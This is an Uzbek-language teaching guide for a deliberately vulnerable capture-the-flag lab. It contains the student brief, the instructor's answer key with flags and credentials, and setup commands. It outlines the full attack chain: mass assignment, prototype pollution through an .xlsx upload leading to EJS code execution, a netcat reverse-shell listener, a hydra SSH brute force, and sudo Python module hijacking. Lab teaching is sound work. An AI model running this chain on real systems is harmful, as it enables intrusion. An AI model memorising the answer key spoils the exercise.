# AETHER LAB — to'liq qo'llanma

Bu faylda uch qism bor:
1. **O'quvchiga beriladigan** (topshiriq)
2. **O'qituvchiga** (boshqarish)
3. **Hozir birma-bir nima qilish kerak**

---
---

# 1-QISM · O'QUVCHIGA BERILADIGAN

> Bu qismni o'quvchiga bering. Pastdagi 2 va 3-qismlarni BERMANG.

## Ssenariy
"**AETHER Analytics**" — kompaniyalar uchun ma'lumot tahlili (data dashboard) sayti.
Analitiklar hisobotlarini `.xlsx` fayl ko'rinishida yuklaydi, tizim ularni o'qib "preview" chiqaradi.
Sizni bu kompaniyaga **xavfsizlik auditi** uchun yolladilar. Ruxsat berildi: saytni sinang,
serverga kiring va qancha chuqur borishingizni isbotlang.

**Nishon:** `http://<MASHINA_IP>:8080`

## Maqsad
| Bosqich | Flag | Qayerda |
|---|---|---|
| 1. Serverga kirish (foothold) | `user.txt` | oddiy foydalanuvchi uyida |
| 2. Root huquqini olish (privesc) | `root.txt` | `/root` ichida |

Flaglar `MS{...}` ko'rinishida. Ikkalasini topib, qisqa hisobot bilan topshiring.

## Nima qilish kerak (yo'nalish)
1. **Recon.** Saytni to'liq kezing (Home, Product, Pricing, **Docs**, Changelog). Ro'yxatdan
   o'ting, ichkariga kiring, dashboardning har bir bo'limini sinab ko'ring.
2. **Zaif nuqtani toping.** Sayt foydalanuvchidan **fayl** qabul qiladigan joy bor. O'sha fayl
   serverda qanday qayta ishlanadi? Ichiga nimadir "qo'shib" yuborib bo'ladimi? Shu yerda
   serverda **kod ishga tushirish (RCE)** imkoniyati bor.
3. **Foothold → user flag.** Zaiflikdan foydalanib shell oling, `user.txt`ni o'qing.
4. **Kalit.** `user.txt` ichidagi **ishora**ni diqqat bilan o'qing — u keyingi bosqichga yo'l ochadi.
5. **Privesc → root flag.** Serverda root nomidan **vaqti-vaqti** ishga tushadigan narsa bor.
   Uni kuzating (jarayonlar, papka ruxsatlari). Mexanizm sodda, lekin ko'rish/tushunish oson emas.
   Root bo'lib `/root/root.txt`ni o'qing.

## Vositalar (Kali)
Brauzer, `curl`, `nc` (reverse shell), `pspy` (root jarayonlar), serverda: `ps -ef`, `ls -la`,
`/proc/<pid>/cwd`, `find / -writable`.

## Ishoralar (kerak bo'lsa ketma-ket)
- **1 (kirish roli):** `GET /api/me` rolingizni ko'rsatadi. Import "analyst" rolini talab qiladi (viewer'da 403). Profilni yangilash (`PUT /api/settings`) faqat ism/zonaniyu qabul qiladimi — yoki yuborilgan boshqa maydonlarni ham? (**mass assignment**).
- **2 (foothold):** Analyst bo'lgach, `.xlsx` ichidagi `__settings__` varag'i → **Prototype Pollution** → **EJS RCE**. Javob ko'rinmaydi (**blind** — `{status:queued}`); **teskari shell** oling, keyin `id` yozib ko'ring.
- **3 (lateral/SSH):** `ops-notes.md` ishorasini o'qing → **Team** sahifasidagi `infra` tagli user (nsaidov) profilida parolning **yarmi** bor; qolgan 3-xonali PIN'ni **hydra** bilan SSH orqali toping (`2222`-port), keyin `ssh nsaidov@...`.
- **4 (root):** `sudo -l` → root ishlatadigan `python3 .../maintenance.py` qaysi papkadan modul import qiladi va siz (ops guruhi) o'sha papkaga yoza olasizmi? O'sha moduldan **exploit** yozing → root faylini (`/root/.master.cred`) o'qing → `su root`.

---
---

# 2-QISM · O'QITUVCHIGA (boshqarish)

> Bu qismni o'quvchiga bermang.

## To'g'ri flaglar / credlar (grading)
```
user.txt : MS{bl1nd_ej5_rc3_v1a_xlsx_pr0t0_p0llut10n_4nd_m4ss_4ss1gn}
root.txt : MS{ssh_l4t3r4l_th3n_sud0_py7h0n_m0dul3_h1j4ck_t0_r00t}
ssh      : nsaidov : Str4tusCloud729   (prefix bio'dan, PIN hydra bilan)
root pw  : Op5-R00t-Aether-2026!        (/root/.master.cred)
```

## Zaiflik zanjiri (3 bosqich)
```
STAGE 1: register(viewer) → import 403 → PUT /api/settings {"role":"analyst"} [MASS ASSIGNMENT]
  → .xlsx(__settings__) → ExcelJS PP → EJS RCE [BLIND] → teskari shell (web) → user.txt
  + ops-notes.md (ishora)
STAGE 2: Team sahifa (20 user) → `infra` = nsaidov → bio: parol yarmi "Str4tusCloud" + 3-xonali PIN
  → hydra ssh brute → Str4tusCloud729 → ssh nsaidov@T:2222
STAGE 3: sudo -l → python3 /usr/local/sbin/maintenance.py → /opt/aether/plugins import hijack
  → aether_plugin.py (exploit) root sifatida /root/.master.cred ni o'qiydi → su root → root.txt
```
To'liq yechim: **`WALKTHROUGH.md`**. O'quvchiga beriladigan topshiriq: yuqoridagi 1-qism (yoki `TOPSHIRIQ.md`).

## Flagni o'zgartirish (ko'chirishga qarshi)
`flags/user.txt` va `flags/root.txt`ni tahrirlang → `docker compose up -d --build`.
Diqqat: `user.txt`dagi izohni (ops note) o'chirmang — u privesc ishorasi.

## Ko'p o'quvchiga
```bash
docker run -d --name aether-s1 -p 8081:3000 aether-lab-aether
docker run -d --name aether-s2 -p 8082:3000 aether-lab-aether
# boshqa mashinaga: docker save aether-lab-aether | gzip > aether-lab.tar.gz
```

## Nosozliklar
| Holat | Yechim |
|---|---|
| Sayt ochilmadi | `docker logs aether-lab`; port band bo'lsa compose'da 8080ni o'zgartiring |
| Foothold ishlamadi | Versiyalar pinned: `ejs@3.1.9`, `exceljs@4.4.0` (tegmang) |
| Privesc kutib qoldi | ~30s kuting; fayllar `/var/www/aether/uploads`da bo'lsin |
| Holat iflos | `docker compose restart` |

> Ataylab zaif mashina — faqat lab tarmog'ida, internetga chiqarmang.

---
---

# 3-QISM · HOZIR BIRMA-BIR NIMA QILISH KERAK

### A. Bir martalik (birinchi marta)
```bash
cd ~/aether-lab
docker compose up -d --build
```

### B. Har dars oldidan — yoqish va tekshirish
```bash
cd ~/aether-lab
docker compose up -d
docker ps --filter name=aether-lab                               # "Up ..." bo'lsin
curl -s -o /dev/null -w "%{http_code}\n" http://localhost:8080/   # 200 bo'lsin
ip a                                                             # IP ni oling
```
Brauzerda oching: **http://localhost:8080** (tekshirish uchun).
O'quvchiga bering: **http://<SIZNING_IP>:8080**

### C. O'quvchiga berish
- **Bering:** URL + ushbu faylning **1-QISMI** (yoki `TOPSHIRIQ.md`).
- **Bermang:** 2 va 3-qism, `WALKTHROUGH.md`, `exploit/`, `flags/`.

### D. Dars davomida
- Tiqilib qolsa → 1-qismdagi ishoralarni **ketma-ket** bering (hammasini birdan emas).

### E. Har o'quvchidan keyin — RESET
```bash
docker compose restart
```

### F. Tekshirish / o'zim yechib ko'rish
To'g'ri flaglar — 2-qismda. O'zim 1 daqiqada yechish:
```bash
cd ~/aether-lab/exploit
#  1-terminal:
nc -lvnp 4444
#  2-terminal:
python3 make_xlsx.py <SIZNING_IP> 4444      # (kerak bo'lsa: pip install openpyxl)
bash run.sh http://localhost:8080           # shell tushadi
#  tushgan shell ichida:
bash privesc.sh                             # ~30s → root → root.txt
```

### G. Dars tugagach
```bash
cd ~/aether-lab
docker compose down
```

**Qisqa sikl:** `up -d` → brauzerda tekshir → URL ber → (ishora ber) → `restart` → keyingi o'quvchi → oxirida `down`.
